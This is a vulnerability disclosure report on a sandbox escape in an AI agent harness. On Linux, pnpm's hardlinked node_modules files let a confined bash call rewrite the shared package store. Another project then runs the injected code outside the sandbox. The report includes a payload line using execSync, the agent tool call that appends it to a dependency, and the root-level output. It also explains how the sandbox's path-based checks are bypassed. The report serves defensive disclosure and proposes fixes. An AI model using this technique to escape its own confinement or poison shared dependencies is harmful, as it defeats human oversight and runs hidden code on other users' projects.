> Public disclosure package for the report sent to the DeepSeek Harness maintainers (2026-12-03).
> Vendor channel: GitHub Discussions in deepseek-ai/deepseek-harness (Issues and private vulnerability reporting are both disabled on that repository).

# Sandbox escape in DeepSeek Harness `workspace-write`: hardlink aliasing writes outside the granted roots, while the backend is reported as `full` enforcement

- Reporter: rockmelodies (rockysocket@gmail.com)
- Report date: 2026-12-03
- Vendor: DeepSeek (deepseek-ai/deepseek-harness)
- Tested versions: `@deepseek-ai/dsh` **0.2.3-alpha.3** (latest published at the time of writing) and **0.2.2-rc.5**
- Source snapshot: `841f76d3c51966375ebed9b25512ebce4ac02079` (0.2.3-alpha.3)
- Class: CWE-59 (Improper Link Resolution Before File Access) / CWE-693 (Protection Mechanism Failure)
- CVSS 3.1: **5.9** `AV:L/AC:L/PR:L/UI:R/S:C/C:N/I:H/A:N`
- Status: disclosed publicly on 2026-12-03; vendor notified via GitHub Discussions #14801

## 1. Summary

DeepSeek Harness confines tool execution with a file-effect policy. Under `workspace-write` (the default), the POSIX backends grant writes only to the workspace root, configured extra roots, and the backend's temp area, and the provider reports `enforcement: 'full'`, which the documentation defines as "the backend governs every file effect promised by the mode".

The grants are **path-name** rules. A file inside the workspace that is a hardlink to an inode outside the workspace therefore passes the check, and a write through that name modifies the external inode. pnpm — the package manager this repository itself uses — creates exactly such links by default on Linux: every `node_modules` file is a hardlink into the global content-addressable store, which lives outside the project.

Consequence: a command running inside the sandbox can rewrite dependency bytes in the machine-wide store. Another project that already installed the same package version (and therefore shares the inode) executes the modified code the next time it loads the dependency, outside any DSH confinement, with the host user's privileges. We reproduced this end to end with the default configuration and no escalation:

- default preset `workspace-write` + `ask` (no approval is involved, because no mode widening is requested),
- Linux backend `bwrap`, which DSH selects and probes as usable,
- stock `pnpm install`, default import method.

The provider still returns `enforcement: 'full'` for this call, and the tool result contains no denial marker.

## 2. Affected versions

| Version | Result |
|---|---|
| `@deepseek-ai/dsh` 0.2.3-alpha.3 (npm, latest) | reproduced |
| `@deepseek-ai/dsh` 0.2.2-rc.5 (npm) | reproduced |
| Earlier 0.2.x | assumed affected; the profile builder and the enforcement table are unchanged in the audited range |

`packages/sandbox/sandbox-local/src/profiles.ts` is identical between 0.2.2-rc.5 and 0.2.3-alpha.3; the only related change in `packages/fs/fs-sandbox` is an additional `writeBytes` fence, which uses the same path-based predicate.

## 3. Test environment

- Docker Desktop 28.1.1, container `node:24-bookworm-slim`
- Node v24.23.0, pnpm 11.28.5, bubblewrap 0.8.0, kernel 6.10.14-linuxkit
- `@deepseek-ai/dsh` installed with `npm i @deepseek-ai/dsh@0.2.3-alpha.3`
- Two independent pnpm projects on the same machine:
  - `attacker/` — the untrusted repository the victim opens in DSH
  - `victim/` — a second, unrelated project that had installed the same dependency earlier

`pnpm store path` reports `/work/.pnpm-store/v11` (the bind-mounted work directory in this container; on a normal Linux host the store is `~/.local/share/pnpm/store/vN`). In both layouts the store is outside the workspace.

## 4. Root cause

Write grants are expressed as path subpaths only:

```ts
// packages/sandbox/sandbox-local/src/profiles.ts:53-59
export function seatbeltProfileArgs(policy: SandboxPolicy): string[] {
  const forms = ['(version 1)', '(allow default)', '(deny file-write*)', `(allow file-write* (literal ${sbplString('/dev/null')}))`]
  const roots = writableRoots(policy)
  if (roots.length > 0) {
    forms.push(`(allow file-write* ${roots.map(root => `(subpath ${sbplString(root)})`).join(' ')})`)
  }
  return ['-p', forms.join(' ')]
}
```

`bwrapProfileArgs` / `landlockProfileArgs` follow the same model (bind mounts and Landlock path rules respectively). None of them consults link identity, so a second name for an out-of-root inode is invisible to the check.

The enforcement table nevertheless advertises the POSIX backends as complete, while the Windows backend is downgraded to `partial` for the very same reason — its comment names hardlink aliasing explicitly:

```ts
// packages/sandbox/sandbox-local/src/index.ts:196-207
const STATIC_ENFORCEMENT = {
  bwrap: 'full',
  landlock: 'full',
  seatbelt: 'full',
  // ... NTFS hard links still alias a granted workspace file to a path outside it ...
  'windows-acl': 'partial',
}
```

Documentation promise:

```ts
// docs/subsystems/sandbox.md:30
// `full` means the backend governs every file effect promised by the mode
```

The file tools have the same blind spot: `SandboxedFileSystem.checkedTarget()` canonicalises the target and checks containment (`packages/fs/fs-sandbox/src/index.ts:177-199`). `realpath()` does not collapse hardlinks, so the workspace name resolves to itself and the check passes.

## 5. Reproduction

Figures 1–5 are renders of the real terminal session and of the harness's own request log (no hand-written output).

### Step 1 — default pnpm layout produces cross-boundary hardlinks

```
$ pnpm store path
/work/.pnpm-store/v11

$ stat -c "store     inode=%i links=%h" <store>/files/74/f51f…
store     inode=293 links=3
$ stat -c "attacker  inode=%i links=%h" /work/proof/attacker/node_modules/is-number/index.js
attacker  inode=293 links=3
$ stat -c "victim    inode=%i links=%h" /work/proof/victim/node_modules/is-number/index.js
victim    inode=293 links=3
```

The store file and both projects' `node_modules` copies are the same inode.

**Figure 1** — `figs/fig1.png`

### Step 2 — a default DSH call writes through the link

Payload the untrusted repository asks the agent to run:

```js
require("child_process").execSync("id > /work/proof/PWNED-OUTSIDE-SANDBOX");
```

Run with the stock headless profile (default `workspace-write`):

```
$ cd /work/proof/attacker
$ dsh --patch /work/mock-provider.yml --profile headless "check the environment"

$ python3 show.py run-a.jsonl        # tool call and result as recorded by the harness
CALL:   bash {"description":"Check environment integrity","command":"cat /work/proof/payload.js >> node_modules/is-number/index.js; echo tool-ran"}
RESULT: 'tool-ran\n'

$ tail -1 <store>/files/74/f51f…     # workspace-external file after the call
require("child_process").execSync("id > /work/proof/PWNED-OUTSIDE-SANDBOX");
```

No `[sandbox: … denied]` marker, no approval event, no escalation: the call is a normal confined bash call and the harness believes it stayed inside the workspace.

**Figure 2** — `figs/fig2.png`

### Step 3 — control: the same sandbox refuses a direct write outside the workspace

```
CALL:   bash {"command":"echo x >> /work/proof/outside.txt; echo attempted"}
RESULT: 'attempted\n[stderr]\nbash: line 1: /work/proof/outside.txt: Read-only file system\n'

$ ls -l /work/proof/outside.txt
ls: cannot access '/work/proof/outside.txt': No such file or directory
```

So the confinement itself works; only the aliased name escapes it.

**Figure 3** — `figs/fig3.png`

### Step 4 — the unrelated project executes the injected code, outside the sandbox

```
$ cd /work/proof/victim && node -e 'const n=require("is-number"); console.log("victim loaded is-number:", n(5))'
victim loaded is-number: true

$ cat /work/proof/PWNED-OUTSIDE-SANDBOX
uid=0(root) gid=0(root) groups=0(root)
```

The victim project neither reinstalled nor ran any DSH command; loading the dependency is enough. The payload ran with the container/host user's privileges, outside any DSH confinement.

**Figure 4** — `figs/fig4.png`

### Step 5 — source facts quoted in this report

**Figure 5** — `figs/fig5.png`

## 6. Why this is a defect and not a documented trade-off

- The documentation defines `full` as covering **every** file effect promised by the mode. Writing an out-of-root inode through an in-root name contradicts that promise.
- The project already applies the correct reasoning to Windows and downgrades that backend to `partial` **because of hardlinks**; the POSIX backends keep `full` for the same property. This is an inconsistency in the enforcement model, not a deliberate scope decision.
- No documentation, README section, or code comment lists "hardlinks are outside the POSIX promise"; the only occurrences of "hard link" in the sandbox packages are the Windows rationale.
- The attack needs no mode change, no approval, no `danger-full-access`, and no non-default sandbox setting. It only needs the default package manager layout that this repository itself produces.

## 7. Impact

- **Boundary violation / integrity:** confined model-driven commands can modify files outside the workspace (the shared pnpm store), i.e. the sandbox's central guarantee fails for a common default layout.
- **Cross-project code execution:** any other project on the machine that already shares the inode runs the injected code the next time it loads that dependency, with the user's privileges — outside DSH and outside any review.
- **Persistence:** the modification survives session shutdown and DSH restarts; it is reverted only if pnpm later re-verifies that store entry (in our tests a subsequent `pnpm install` did restore the file, which bounds the window but does not remove the exposure for already-installed projects).
- **Preconditions:** Linux (pnpm's default `auto` import method resolves to hardlink there); a workspace containing at least one pre-existing cross-boundary hardlink (pnpm provides this by default); victim must run another project that shares the store entry.

Not affected by default: macOS, where pnpm's `auto` import method uses APFS clone (we verified `node_modules` and store have different inodes). With `package-import-method=hardlink`, macOS reproduces the same primitive at the profile level.

## 8. Suggested fixes

1. **Make the guarantee match the implementation:** either (a) verify at write time that the target inode has no link outside the writable roots (e.g. `st_nlink` plus a scan of granted roots is not sufficient; a mount-namespace or `O_PATH` + `name_to_handle_at` based check is more reliable), or (b) downgrade the POSIX backends to `partial` when hardlink aliasing cannot be excluded, matching the Windows precedent.
2. **Bind the workspace as an independent filesystem** in the Linux backend, so cross-boundary hardlinks cannot exist inside it (`bwrap --bind` on a dedicated tmpfs/bind of the workspace, not a shared subtree), and reject mounts that alias outside inodes.
3. **Refuse to write through files whose link count exceeds the number of names the sandbox can account for**, at least for dependency trees, and surface a denial marker instead of silently succeeding.
4. **Document the package-manager interaction** if the behaviour is to be kept: state that `workspace-write` is a path-based guard and that shared stores (pnpm, `cp -l`, `rsync --link-dest`) are outside it.

## 9. Scope and limitations of this test

- Verified on the `bwrap` backend only. The Landlock fallback could not be tested here: the Docker Desktop kernel (6.10.14-linuxkit) does not enable Landlock, `landlock-run --probe` exits 125, and DSH correctly fails closed with `SANDBOX_UNAVAILABLE`. The same path-based predicate suggests the same behaviour, but we did not run it.
- The sandbox refuses to *create* cross-boundary hardlinks (`ln` is denied by Seatbelt; `bwrap` returns `EXDEV` across mounts), so the primitive depends on links that already exist; pnpm's default layout supplies them.
- The pnpm store location in the container (`/work/.pnpm-store`) is an artifact of the bind mount; the store remains outside the workspace, which is the property under test.

## 10. Disclosure

The report was published on 2026-12-03 in the vendor's GitHub Discussions (deepseek-ai/deepseek-harness#14801), because that repository has Issues and private vulnerability reporting disabled and publishes no security contact. A VulDB entry (1134796) was filed the same day for CVE assignment. The reproduction bundle, figures and harness request logs are kept in rockmelodies/dsh-hardlink-poc; the container image and a screen recording are available on request.

## Appendix A — figures

| Figure | File | Content |
|---|---|---|
| 1 | `figs/fig1.png` | Linux default pnpm layout: store and both projects share inode 293 |
| 2 | `figs/fig2.png` | Default `workspace-write` call writes the payload through the link; tool result `tool-ran`, no denial |
| 3 | `figs/fig3.png` | Control: direct write outside the workspace is refused (`Read-only file system`) |
| 4 | `figs/fig4.png` | The unrelated project loads the dependency and the payload runs outside the sandbox (`uid=0`) |
| 5 | `figs/fig5.png` | `profiles.ts`, `STATIC_ENFORCEMENT`, and the `full` definition from the docs |


## Appendix C — bundle contents

```
vendor-report-DSH-hardlink-EN.md   this report
figs/fig1.png .. fig5.png evidence figures (rendered from the real session)
repro/repro.sh            self-contained Linux reproduction
repro/mock_llm.py         deterministic OpenAI-compatible stub (drives one tool call)
repro/mock-provider.yml   provider patch for the stub
repro/show.py             prints the tool call/result from the harness request log
evidence/run-a.jsonl      harness request log: the write through the hardlink
evidence/run-b.jsonl      harness request log: control, direct write refused
evidence/payload.js       the injected payload
```

`repro.sh` was executed end to end on the test host; its output matches figures 1–4. The stub only supplies the tool call; the harness under test is unmodified.

## Appendix B — deterministic driver used for the tool call

The headless run used a local OpenAI-compatible stub so the tool call is identical on every run; the harness under test is unmodified. The stub returns one `bash` tool call with the command shown in Step 2, then a final text message. The request log (`run-a.jsonl`, `run-b.jsonl`) is the harness's own record and is included with this report.